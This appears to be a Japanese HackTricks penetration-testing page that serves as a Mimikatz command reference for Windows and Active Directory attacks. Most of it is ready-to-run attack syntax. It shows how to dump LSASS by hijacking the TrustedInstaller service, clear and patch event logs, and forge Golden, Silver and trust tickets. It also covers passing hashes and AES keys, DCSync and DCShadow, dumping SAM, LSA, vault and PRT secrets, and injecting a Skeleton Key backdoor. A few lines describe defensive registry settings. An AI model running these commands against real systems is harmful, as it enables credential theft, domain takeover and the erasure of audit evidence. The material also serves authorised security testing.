# Mimikatz

{{#include ../../banners/hacktricks-training.md}}


**このページは[adsecurity.org](https://adsecurity.org/?page_id=1821)のページを基にしています**。詳細については元のページをご確認ください!<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="lm-and-clear-text-in-memory"></span>メモリ内のLMハッシュと平文

Windows 8.1およびWindows Server 2012 R2以降では、認証情報の窃取を防ぐため、重要な対策が実装されています。

- セキュリティ強化のため、**LMハッシュと平文パスワード**はメモリに保存されなくなりました。LSASSに「平文」パスワードがキャッシュされないようにDigest認証を無効化するには、特定のレジストリ設定である _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest "UseLogonCredential"_ をDWORD値`0`に設定する必要があります。

- **LSA保護**は、不正なメモリ読み取りやコードインジェクションからローカルセキュリティ機関（LSA）プロセスを保護するために導入されました。これは、LSASSを保護されたプロセスとしてマークすることで実現されます。LSA保護を有効にするには、次の操作を行います。
  1. _HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Lsa_ のレジストリを変更し、`RunAsPPL`を`dword:00000001`に設定します。
  2. 管理対象デバイス全体にこのレジストリ変更を適用するグループポリシーオブジェクト（GPO）を実装します。

こうした保護があるにもかかわらず、Mimikatzなどのツールは特定のドライバーを使ってLSA保護を回避できます。ただし、そのような操作はイベントログに記録される可能性があります。

最新のワークステーションでは、**Windows 11 22H2以降およびWindows Server 2025のドメイン参加済み非DCシステムの多くでCredential Guardが既定で有効**になり、さらに**新規インストールしたWindows 11 22H2以降ではLSASSのPPL化が既定で有効**になるため、これはいっそう重要です。実際には、`sekurlsa::logonpasswords`で取得できる情報は、従来の手法で期待されていたほど多くないことがよくあります。そのため、攻撃者はますます**オフラインのミニダンプ**、**Kerberosキーの抽出（`sekurlsa::ekeys`）**、または**CloudAP/PRT向けモジュール**へと手法を切り替えています。保護については、[Windowsの認証情報保護](credentials-protections.md)をご覧ください。

### <span class="translation-source-anchor" id="counteracting-sedebugprivilege-removal"></span>SeDebugPrivilegeの削除への対抗

管理者は通常SeDebugPrivilegeを持っており、これによってプログラムをデバッグできます。この特権を制限すると、不正なメモリダンプを防止できます。メモリダンプは、攻撃者がメモリから認証情報を抜き出すためによく使う手法です。ただし、この特権を削除しても、TrustedInstallerアカウントはサービス構成をカスタマイズすることで、引き続きメモリダンプを実行できます。

```bash
sc config TrustedInstaller binPath= "C:\\Users\\Public\\procdump64.exe -accepteula -ma lsass.exe C:\\Users\\Public\\lsass.dmp"
sc start TrustedInstaller
```

これにより、`lsass.exe`のメモリをファイルにダンプし、そのファイルを別のシステムで解析して認証情報を抽出できます。

```
# privilege::debug
# sekurlsa::minidump lsass.dmp
# sekurlsa::logonpasswords
```

## <span class="translation-source-anchor" id="mimikatz-options"></span>Mimikatzのオプション

Mimikatzによるイベントログの改ざんには、主にイベントログの消去と、新しいイベントが記録されないようにイベントサービスへパッチを適用することの2つがあります。これらを実行するコマンドを以下に示します。

#### <span class="translation-source-anchor" id="clearing-event-logs"></span>イベントログの消去

Mimikatzには`event::clear`が用意されています。選択したクラシックログに対して、Windowsのイベントログ消去APIを呼び出します。既定値は`Security`です。`/log:`で別のログを指定でき、実行者にはそのログを消去する権限が必要です。これは、新しいレコードの書き込みを停止しようとする`event::drop`とは異なります。<sup>[[4]](#references)</sup>

```bash
mimikatz "event::clear /log:Security" exit
```

#### <span class="translation-source-anchor" id="experimental-feature-patching-the-event-service"></span>実験的機能：Event Serviceのパッチ適用

- **コマンド**：`event::drop`
- この実験的なコマンドは、Event Logging Serviceの動作を変更し、新しいイベントが記録されないようにすることを目的としています。
- 例：`mimikatz "privilege::debug" "event::drop" exit`

- `privilege::debug`コマンドにより、Mimikatzはシステムサービスを変更するために必要な権限で動作します。
- 次に、`event::drop`コマンドがEvent Logging Serviceにパッチを適用します。

### <span class="translation-source-anchor" id="kerberos-ticket-attacks"></span>Kerberosチケット攻撃

以下のコマンドを、構文を手早く確認するためのリマインダーとして使用してください。[Golden Ticket](../active-directory-methodology/golden-ticket.md)、[Silver Ticket](../active-directory-methodology/silver-ticket.md)、[Diamond Ticket](../active-directory-methodology/diamond-ticket.md)、[Over-Pass-the-Hash / Pass-the-Key](../active-directory-methodology/over-pass-the-hash-pass-the-key.md)の専用ページには、最新のAES/PAC/opsecに関する注意点が記載されています。

### <span class="translation-source-anchor" id="golden-ticket-creation"></span>Golden Ticketの作成

Golden Ticketを使うと、ドメイン全体でユーザーになりすましてアクセスできます。主要なコマンドとパラメーター：

- コマンド：`kerberos::golden`
- Parameters:
  - `/domain`：ドメイン名。
  - `/sid`：ドメインのセキュリティ識別子（SID）。
  - `/user`：なりすますユーザー名。
  - `/krbtgt`：ドメインのKDCサービスアカウントのNTLMハッシュ。
  - `/ptt`：チケットをメモリに直接挿入します。
  - `/ticket`：チケットを後で使用できるように保存します。

Example:

```bash
mimikatz "kerberos::golden /user:admin /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /krbtgt:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="silver-ticket-creation"></span>Silver Ticketの作成

Silver Ticketを使うと、特定のサービスへのアクセス権を取得できます。主要なコマンドとパラメーター：

- コマンド：Golden Ticketと同様ですが、特定のサービスを対象とします。
- Parameters:
  - `/service`：対象のサービス（例：cifs、http）。
  - その他のパラメーターはGolden Ticketと同様です。

Example:

```bash
mimikatz "kerberos::golden /user:user /domain:example.com /sid:S-1-5-21-123456789-123456789-123456789 /target:service.example.com /service:cifs /rc4:ntlmhash /ptt" exit
```

### <span class="translation-source-anchor" id="trust-ticket-creation"></span>Trust Ticketの作成

Trust Ticketは、信頼関係を利用してドメイン間のリソースにアクセスするために使用されます。主なコマンドとパラメーター:

- コマンド: Golden Ticketに似ていますが、信頼関係向けです。
- Parameters:
  - `/target`: ターゲットドメインのFQDN。
  - `/rc4`: 信頼アカウントのNTLMハッシュ。

Example:

```bash
mimikatz "kerberos::golden /domain:child.example.com /sid:S-1-5-21-123456789-123456789-123456789 /sids:S-1-5-21-987654321-987654321-987654321-519 /rc4:ntlmhash /user:admin /service:krbtgt /target:parent.example.com /ptt" exit
```

### <span class="translation-source-anchor" id="additional-kerberos-commands"></span>その他のKerberosコマンド

- **チケットの一覧表示**:

  - コマンド: `kerberos::list`
  - 現在のユーザーセッションにあるすべてのKerberosチケットを一覧表示します。

- **キャッシュを渡す**: `kerberos::ptc`はMIT/Heimdalの`.ccache`ファイルを読み込みます。`.kirbi`ファイルは**読み込みません**。ファイルパスを位置引数として指定します: `mimikatz "kerberos::ptc C:\Temp\user.ccache" exit`.<sup>[[5]](#references)</sup>

- **チケットを渡す**: `kerberos::ptt`は`.kirbi`ファイル、またはそのようなファイルを含むディレクトリを読み込みます。位置引数としてパスを指定します。`/ticket:`は使いません: `mimikatz "kerberos::ptt C:\Temp\ticket.kirbi" exit`。より広範な手順については、[チケットを渡す](../active-directory-methodology/pass-the-ticket.md)を参照してください。<sup>[[6]](#references)</sup>

- **チケットの消去**:
  - コマンド: `kerberos::purge`
  - セッションからすべてのKerberosチケットを消去します。
  - 競合を避けるため、チケット操作コマンドを使用する前に実行すると便利です。

### <span class="translation-source-anchor" id="over-pass-the-hash--pass-the-key"></span>ハッシュのオーバーパス／キーのパス

`RC4`が無効または不安定な場合、MimikatzはNTハッシュだけを使うのではなく、**AES128/AES256 Kerberosキー**を現在のログオンセッションにパッチできます。これは、`sekurlsa::pth`をNTLM専用として扱うよりも、通常は最新のドメインに適しています。<sup>[[1]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::ekeys" exit
mimikatz "sekurlsa::pth /user:svc_sql /domain:corp.local /aes256:<AES256_HEX> /run:powershell.exe" exit
mimikatz "sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /impersonate" exit
```

`/impersonate`を指定すると、新しいコンソールを起動せずに現在のプロセスを再利用します。同じコンテキストで`lsadump::dcsync`などをすぐに実行したい場合に便利です。

### <span class="translation-source-anchor" id="active-directory-tampering"></span>Active Directoryの改ざん

- **DCShadow**: マシンを一時的にDCとして動作させ、ADオブジェクトを操作します。[DCShadow](../active-directory-methodology/dcshadow.md)を参照してください。

  - `mimikatz "lsadump::dcshadow /object:targetObject /attribute:attributeName /value:newValue" exit`

- **DCSync**: DCを模倣してパスワードデータを要求します。[DCSync](../active-directory-methodology/dcsync.md)を参照してください。
  - `mimikatz "lsadump::dcsync /user:targetUser /domain:targetDomain" exit`

### <span class="translation-source-anchor" id="credential-access"></span>認証情報へのアクセス

- **LSADUMP::LSA**: LSAから認証情報を抽出します。

  - `mimikatz "lsadump::lsa /inject" exit`

- **LSADUMP::NetSync**: コンピューターアカウントのパスワードデータを使ってDCになりすまします。

  - _元のコンテキストには、NetSync用の具体的なコマンドはありません。_

- **LSADUMP::SAM**: ローカルSAMデータベースにアクセスします。

  - `mimikatz "lsadump::sam" exit`

- **LSADUMP::Secrets**: レジストリに保存されたシークレットを復号します。

  - `mimikatz "lsadump::secrets" exit`

- **LSADUMP::SetNTLM**: ユーザーの新しいNTLMハッシュを設定します。

  - `mimikatz "lsadump::setntlm /user:targetUser /ntlm:newNtlmHash" exit`

- **LSADUMP::Trust**: 信頼関係の認証情報を取得します。
  - `mimikatz "lsadump::trust" exit`

### <span class="translation-source-anchor" id="cloud-credentials--entra-id"></span>クラウド認証情報 / Entra ID

**Entra ID**または**ハイブリッド参加済み**のホストでは、`sekurlsa::cloudap`によって、LSASSからキャッシュされた**プライマリ更新トークン（PRT）** のマテリアルを取得できる場合があります。その`ProofOfPossesionKey.KeyValue`は、DPAPIで保護されたセッションキーブロブであり、すでに復号されたキーではありません。<sup>[[7]](#references)[[8]](#references)</sup> `/unprotect`を使うには、`dpapi::cloudapkd`を`SYSTEM`として実行します（たとえば、昇格済みのMimikatzセッションで `token::elevate`を実行します）。または、先に`sekurlsa::dpapi`でMimikatzのキ​​ャッシュにキーを読み込みます。`privilege::debug`だけでは、DPAPIの呼び出し元コンテキストは切り替わりません。<sup>[[8]](#references)</sup>

```bash
mimikatz "privilege::debug" "sekurlsa::cloudap" "token::elevate" "dpapi::cloudapkd /keyvalue:<KEYVALUE> /unprotect" exit
mimikatz "dpapi::cloudapkd /context:<CONTEXT> /derivedkey:<DERIVED_KEY> /prt:<PRT>" exit
```

最初のコマンドの**一致する** `Context`と`Derived Key`を2つ目のコマンドにコピーします。コンテキストが指定されていない場合、Mimikatzは新しいコンテキストを生成します。TPMで保護されたキーであっても、Mimikatzは元のデバイス上でTPMを使って署名キーを導出する場合があります。クリアキーをエクスポートする必要はありませんが、導出キーの取得に成功すると、ブラウザーのCookieに署名できます。<sup>[[7]](#references)</sup>

PRT文字列だけでは不十分です。Microsoft Entraでは、関連付けられたセッションキーを所有していることの証明が必要です。<sup>[[9]](#references)</sup>他のマスターキーの選択肢については[DPAPIキーの復旧](../windows-local-privilege-escalation/dpapi-extracting-passwords.md) を、クラウド側の一連の手順については[PRTを使った認証](https://cloud.hacktricks.wiki/en/pentesting-cloud/azure-security/az-lateral-movement-cloud-on-prem/pass-the-prt.html)を参照してください。

### <span class="translation-source-anchor" id="miscellaneous"></span>その他

- **MISC::Skeleton**: DC上のLSASSにバックドアを注入します。
  - `mimikatz "privilege::debug" "misc::skeleton" exit`

### <span class="translation-source-anchor" id="privilege-escalation"></span>権限昇格

- **PRIVILEGE::Backup**: バックアップ権限を取得します。

  - `mimikatz "privilege::backup" exit`

- **PRIVILEGE::Debug**: デバッグ権限を取得します。
  - `mimikatz "privilege::debug" exit`

### <span class="translation-source-anchor" id="credential-dumping"></span>認証情報のダンプ

- **SEKURLSA::LogonPasswords**: ログオンしているユーザーの認証情報を表示します。

  - `mimikatz "sekurlsa::logonpasswords" exit`

- **SEKURLSA::Tickets**: メモリからKerberosチケットを抽出します。
  - `mimikatz "sekurlsa::tickets /export" exit`

### <span class="translation-source-anchor" id="sid-and-token-manipulation"></span>SIDとトークンの操作

- **SID::add/modify**：SIDとSIDHistoryを変更します。

  - 追加：`mimikatz "sid::add /user:targetUser /sid:newSid" exit`
  - 変更：_元のコンテキストに変更用の特定のコマンドはありません。_

- **TOKEN::Elevate**：トークンを偽装します。
  - `mimikatz "token::elevate /domainadmin" exit`

### <span class="translation-source-anchor" id="terminal-services"></span>ターミナルサービス

- **TS::MultiRDP**：複数のRDPセッションを許可します。

  - `mimikatz "ts::multirdp" exit`

- **TS::Sessions**：TS/RDPセッションを一覧表示します。
  - _元のコンテキストには、TS::Sessionsの具体的なコマンドは記載されていません。_

### Vault

- Windows Vaultからパスワードを抽出します。
  - `mimikatz "vault::cred /patch" exit`




## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Hacker Tools – Mimikatzモジュール](https://tools.thehacker.recipes/mimikatz/modules/)
- [2] [Synacktiv – WHFBとEntra ID：新しいキャッシュフローの紹介](https://www.synacktiv.com/en/publications/whfb-and-entra-id-say-hello-to-your-new-cache-flow)
- [3] [Mimikatzコマンドリファレンス](https://adsecurity.org/?page_id=1821)
- [4] [Mimikatzイベントモジュールのソース](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kuhl_m_event.c)
- [5] [Mimikatz ccacheモジュールのソース](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos_ccache.c)
- [6] [Mimikatz Kerberosモジュールのソース](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/kerberos/kuhl_m_kerberos.c)
- [7] [Mimikatz CloudAP DPAPIの実装](https://github.com/gentilkiwi/mimikatz/blob/master/mimikatz/modules/dpapi/packages/kuhl_m_dpapi_cloudap.c)
- [8] [Primary Refresh Tokenをさらに詳しく調べる](https://dirkjanm.io/digging-further-into-the-primary-refresh-token/)
- [9] [Microsoft EntraのPrimary Refresh Token保護](https://learn.microsoft.com/en-us/entra/identity/devices/concept-primary-refresh-token)
{{#include ../../banners/hacktricks-training.md}}
